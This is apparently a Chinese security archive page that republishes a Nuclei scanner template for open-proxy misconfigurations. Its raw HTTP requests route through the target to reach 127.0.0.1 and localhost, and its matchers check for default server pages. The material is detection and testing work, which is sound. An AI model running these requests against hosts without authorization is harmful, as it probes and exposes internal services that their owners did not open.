---
title: 'open-proxy-localhost: Open Proxy to Other Web Ports via Proxy''s localhost Interface'
cve: ''
severity: 高危
type: ''
vendor: ''
product: open-proxy-localhost
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/open-proxy-localhost.yaml
biupoc_url: https://poc.biu.life/ti/7NSk0HZfE_e0p_sbde4ZjPdaSGAXUpepCIWkO46_u9nSTSgAbTDBAqkmlIvbP02jbEMXnh26LlNBuNXMOYdhxYcG1s-ZnNThHcydWmBm3EudbU0SD35lofQiNOo
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/open-proxy-localhost.yaml
- https://s4e.io/tools/open-proxy-http-port-scan-misconfiguration-scanner
- https://projectdiscovery.io/blog/abusing-reverse-proxies-internal-access
- https://serverfault.com/questions/615670/proxy-a-remote-web-host-to-appear-as-localhost-via-ssh-tunnel
- https://superuser.com/questions/1128271/accessing-localhost-through-a-proxy
- https://stackoverflow.com/questions/958504/redirect-localhost-through-proxy
- https://github.com/foxyproxy/browser-extension/issues/178
- https://husarnet.com/blog/reverse-proxy-gui/
- https://jupyter-server-proxy.readthedocs.io/en/latest/arbitrary-ports-hosts.html
- https://www.sitepoint.com/accessing-localhost-from-anywhere/
---

# open-proxy-localhost: Open Proxy to Other Web Ports via Proxy's localhost Interface

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7NSk0HZfE_e0p_sbde4ZjPdaSGAXUpepCIWkO46_u9nSTSgAbTDBAqkmlIvbP02jbEMXnh26LlNBuNXMOYdhxYcG1s-ZnNThHcydWmBm3EudbU0SD35lofQiNOo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：open-proxy-localhost
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The host is configured as a proxy which allows access to web ports on the host's internal interface.

## PoC

```yaml
id: open-proxy-localhost

info:
  name: Open Proxy to Other Web Ports via Proxy's localhost Interface
  author: sullo
  severity: high
  description: The host is configured as a proxy which allows access to web ports on the host's internal interface.
  remediation: Disable the proxy or restrict configuration to only allow access to approved hosts/ports.
  reference:
    - https://blog.projectdiscovery.io/abusing-reverse-proxies-internal-access/
    - https://en.wikipedia.org/wiki/Open_proxy
    - https://www.acunetix.com/vulnerabilities/web/apache-configured-to-run-as-proxy/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-441,CWE-918
  metadata:
    max-request: 6
  tags: exposure,config,proxy,misconfig,fuzz,vuln

http:
  - raw:
      - |+
        GET / HTTP/1.1
        Host: {{Hostname}}

      - |+
        GET http://somethingthatdoesnotexist/ HTTP/1.1
        Host: somethingthatdoesnotexist

      - |+
        GET http://127.0.0.1/ HTTP/1.1
        Host: 127.0.0.1

      - |+
        GET https://127.0.0.1/ HTTP/1.1
        Host: 127.0.0.1

      - |+
        GET http://localhost/ HTTP/1.1
        Host: localhost

      - |+
        GET https://localhost/ HTTP/1.1
        Host: localhost

    unsafe: true
    stop-at-first-match: true
    matchers:
      - type: dsl
        condition: or
        dsl:
          - (!contains(body_1, "<title>IIS7</title>") && !contains(body_2, "<title>IIS7</title>")) && (contains(body_3, "<title>IIS7</title>") || contains(body_4, "<title>IIS7</title>") || contains(body_5, "<title>IIS7</title>") || contains(body_6, "<title>IIS7</title>"))
          - (!contains(body_1, "503 Service Unavailable") && !contains(body_2, "503 Service Unavailable")) && (contains(body_3, "503 Service Unavailable") || contains(body_4, "503 Service Unavailable") || contains(body_5, "503 Service Unavailable") || contains(body_6, "503 Service Unavailable"))
          - (!contains(body_1, "default welcome page") && !contains(body_2, "default welcome page")) && (contains(body_3, "default welcome page") || contains(body_4, "default welcome page") || contains(body_5, "default welcome page") || contains(body_6, "default welcome page"))
          - (!contains(body_1, "IIS Windows Server") && !contains(body_2, "IIS Windows Server")) && (contains(body_3, "IIS Windows Server") || contains(body_4, "IIS Windows Server") || contains(body_5, "IIS Windows Server") || contains(body_6, "IIS Windows Server"))
          - (!contains(body_1, "Microsoft Azure App") && !contains(body_2, "Microsoft Azure App")) && (contains(body_3, "Microsoft Azure App") || contains(body_4, "Microsoft Azure App") || contains(body_5, "Microsoft Azure App") || contains(body_6, "Microsoft Azure App"))
          - (!contains(body_1, "Welcome to IIS") && !contains(body_2, "Welcome to IIS")) && (contains(body_3, "Welcome to IIS") || contains(body_4, "Welcome to IIS") || contains(body_5, "Welcome to IIS") || contains(body_6, "Welcome to IIS"))
          - (!contains(body_1, "Welcome to Microsoft Windows") && !contains(body_2, "Welcome to Microsoft Windows")) && (contains(body_3, "Welcome to Microsoft Windows") || contains(body_4, "Welcome to Microsoft Windows") || contains(body_5, "Welcome to Microsoft Windows") || contains(body_6, "Welcome to Microsoft Windows"))
          - (!contains(body_1, "Welcome to Windows") && !contains(body_2, "Welcome to Windows")) && (contains(body_3, "Welcome to Windows") || contains(body_4, "Welcome to Windows") || contains(body_5, "Welcome to Windows") || contains(body_6, "Welcome to Windows"))
          - (!contains(body_1, "Welcome to Windows") && !contains(body_2, "Welcome to Windows")) && (contains(body_3, "Welcome to Windows") || contains(body_4, "Welcome to Windows") || contains(body_5, "Welcome to Windows") || contains(body_6, "Welcome to Windows"))
          - (!contains(body_1, "It works") && !contains(body_2, "It works")) && (contains(body_3, "It works") || contains(body_4, "It works") || contains(body_5, "It works") || contains(body_6, "It works"))
# digest: 4a0a004730450221008f6ab2b45632a80590caf5c64bbfe2e51bf77d7ac2d3187e66bf127bd6de942302202b407e6cae685f77e0686f6e8833b5e6bdb4483262baec41e7c3b21296c761a6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_open-proxy-localhost-open-proxy-to-other-web-ports-via-proxy-s-localhost-interface.yaml`](../../pocs/2025/2025_open-proxy-localhost-open-proxy-to-other-web-ports-via-proxy-s-localhost-interface.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/open-proxy-localhost.yaml
- https://s4e.io/tools/open-proxy-http-port-scan-misconfiguration-scanner
- https://projectdiscovery.io/blog/abusing-reverse-proxies-internal-access
- https://serverfault.com/questions/615670/proxy-a-remote-web-host-to-appear-as-localhost-via-ssh-tunnel
- https://superuser.com/questions/1128271/accessing-localhost-through-a-proxy
- https://stackoverflow.com/questions/958504/redirect-localhost-through-proxy
- https://github.com/foxyproxy/browser-extension/issues/178
- https://husarnet.com/blog/reverse-proxy-gui/
- https://jupyter-server-proxy.readthedocs.io/en/latest/arbitrary-ports-hosts.html
- https://www.sitepoint.com/accessing-localhost-from-anywhere/
